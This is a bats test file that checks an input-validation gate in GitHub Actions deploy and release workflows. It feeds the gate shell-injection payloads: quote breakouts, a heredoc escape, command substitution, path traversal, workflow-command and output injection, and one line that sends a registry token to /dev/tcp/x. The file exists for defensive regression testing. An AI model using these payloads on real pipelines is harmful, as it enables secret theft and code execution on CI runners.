#!/usr/bin/env bats
# Exercises the REAL "Validate caller inputs" step of docker-deploy-ssh.yml by extracting its
# `run:` block from the YAML and executing it, rather than reimplementing the logic here (which
# could drift). Same extraction approach as .github/scripts/lint-composite-actions.sh.
#
# Every payload below was demonstrated to execute before this gate existed: `deploy_path` and
# `api_tag` reach `ssh "..." "mkdir -p '<v>'"` and `printf 'API_IMAGE=%s\n' '<v>'` inside the
# `ssh <<'ENDSSH'` heredoc. A quoted heredoc does NOT protect them, because ${{ }} is substituted
# into the script text before any shell parses it.

setup() {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  WF="$REPO_ROOT/.github/workflows/docker-deploy-ssh.yml"
  GATE="$(yq eval '.jobs.deploy.steps[] | select(.name == "Validate caller inputs") | .run' "$WF")"
  [ -n "$GATE" ] || { echo "gate step not found in $WF" >&2; return 1; }
}

# Runs the real gate with valid defaults, overriding one variable with the payload.
gate_with() {
  local var="$1" value="$2"
  DEPLOY_ENVIRONMENT=homologation \
  DEPLOY_PATH=/srv/stacks/app \
  SERVICE_NAME=api \
  COMPOSE_FILE=docker-compose.yml \
  COMPOSE_ENV_FILE=.env \
  RUNTIME_ENV_FILENAME=.env.backend \
  API_IMAGE=ghcr.io/owner/app \
  API_TAG=v1.2.3 \
  HEALTH_URL=https://example.test/health \
  env "$var=$value" bash -c "$GATE"
}

@test "control: a fully valid input set passes" {
  run gate_with API_TAG v1.2.3
  [ "$status" -eq 0 ]
}

@test "empty optional inputs are allowed (api_image/api_tag/health_url/deploy_path default to empty)" {
  run gate_with API_TAG ""
  [ "$status" -eq 0 ]
  run gate_with HEALTH_URL ""
  [ "$status" -eq 0 ]
}

@test "api_tag: naive single-quote breakout is refused" {
  run gate_with API_TAG "v1'; id; echo '"
  [ "$status" -eq 1 ]
}

@test "api_tag: the adapted payload that traversed the consumer's resolve step is refused" {
  run gate_with API_TAG "v1'\"'\"'; id; echo '\"'\"'"
  [ "$status" -eq 1 ]
}

@test "api_tag: newline + ENDSSH (closes the remote heredoc, runs on the deploy runner) is refused" {
  run gate_with API_TAG "$(printf 'v1\nENDSSH\nid\n')"
  [ "$status" -eq 1 ]
}

@test "api_image: single-quote breakout that exfiltrated GHCR_PAT is refused" {
  run gate_with API_IMAGE "ghcr.io/o/i'; printf %s \"\$GHCR_AUTH_TOKEN\" >/dev/tcp/x/1; echo '"
  [ "$status" -eq 1 ]
}

@test "deploy_path: single-quote breakout in the mkdir step is refused" {
  run gate_with DEPLOY_PATH "/srv/stacks/app'; id; echo '"
  [ "$status" -eq 1 ]
}

@test "deploy_path: command substitution (runs on the runner, inside double quotes) is refused" {
  run gate_with DEPLOY_PATH '/srv/stacks/$(id)'
  [ "$status" -eq 1 ]
}

@test "deploy_path: must be absolute, and '..' is refused" {
  run gate_with DEPLOY_PATH "srv/stacks/app"
  [ "$status" -eq 1 ]
  run gate_with DEPLOY_PATH "/srv/../etc"
  [ "$status" -eq 1 ]
}

@test "health_url: backtick substitution is refused" {
  run gate_with HEALTH_URL 'https://x.test/`id`'
  [ "$status" -eq 1 ]
}

@test "service_name: shell metacharacters and uppercase are refused" {
  run gate_with SERVICE_NAME "api; id"
  [ "$status" -eq 1 ]
  run gate_with SERVICE_NAME "API"
  [ "$status" -eq 1 ]
}

@test "compose_env_file / runtime_env_filename must look like a dotfile" {
  run gate_with COMPOSE_ENV_FILE "../../etc/passwd"
  [ "$status" -eq 1 ]
  run gate_with RUNTIME_ENV_FILENAME "env.backend; id"
  [ "$status" -eq 1 ]
}

@test "required inputs are refused when empty" {
  run gate_with SERVICE_NAME ""
  [ "$status" -eq 1 ]
  run gate_with COMPOSE_FILE ""
  [ "$status" -eq 1 ]
}

# ---------------------------------------------------------------------------
# github-release.yml: VERSION reaches `git rev-parse "<tag>"`, `git tag -a "<tag>"` and a
# github-script body as interpolated text, in a job with contents: write. It is caller-supplied
# either way — inputs.release_version, or whatever package.json's version field holds.

setup_release_gate() {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  RELEASE_WF="$REPO_ROOT/.github/workflows/github-release.yml"
  RGATE="$(yq eval '.jobs.release.steps[] | select(.id == "vars") | .run' "$RELEASE_WF")"
  [ -n "$RGATE" ] || { echo "vars step not found in $RELEASE_WF" >&2; return 1; }
}

release_gate_with() {
  setup_release_gate
  local tmp; tmp="$(mktemp -d)"
  # GITHUB_OUTPUT must exist; package.json is never read when release_version is set.
  GITHUB_OUTPUT="$tmp/out" RELEASE_VERSION="$1" bash -c "$RGATE"
}

@test "release: plain semver is accepted" {
  run release_gate_with "1.2.3"
  [ "$status" -eq 0 ]
}

@test "release: semver with prerelease/build metadata is accepted" {
  run release_gate_with "1.2.3-rc.1"
  [ "$status" -eq 0 ]
  run release_gate_with "1.2.3+build.5"
  [ "$status" -eq 0 ]
}

@test "release: semver with BOTH prerelease and build metadata is accepted" {
  # Regressão: a primeira versão deste portão usava ([-+]…)? — um sufixo só — e recusava
  # estes dois, que são semver válido e que o código anterior ao portão aceitava.
  run release_gate_with "1.2.3-rc.1+build.5"
  [ "$status" -eq 0 ]
  run release_gate_with "1.0.0-beta+exp.sha.5114f85"
  [ "$status" -eq 0 ]
}

@test "release: the error message cannot emit workflow commands" {
  # `echo "::error::… (got: $VERSION)"` com newline no valor emitiria ::… próprio no log.
  run release_gate_with "$(printf '1.0.0\n::set-output name=x::y\n')"
  [ "$status" -eq 1 ]
  [[ "$output" != *"::set-output"* ]]
}

@test "release: command substitution in the version is refused" {
  run release_gate_with '1.0.0$(id>PWN_REL)'
  [ "$status" -eq 1 ]
  [ ! -e PWN_REL ]
}

@test "release: backtick substitution in the version is refused" {
  run release_gate_with '1.0.0`id`'
  [ "$status" -eq 1 ]
}

@test "release: newline injecting an extra GITHUB_OUTPUT key is refused" {
  run release_gate_with "$(printf '1.0.0\nexists=true\n')"
  [ "$status" -eq 1 ]
}

@test "release: a non-semver string is refused outright" {
  run release_gate_with "latest"
  [ "$status" -eq 1 ]
}
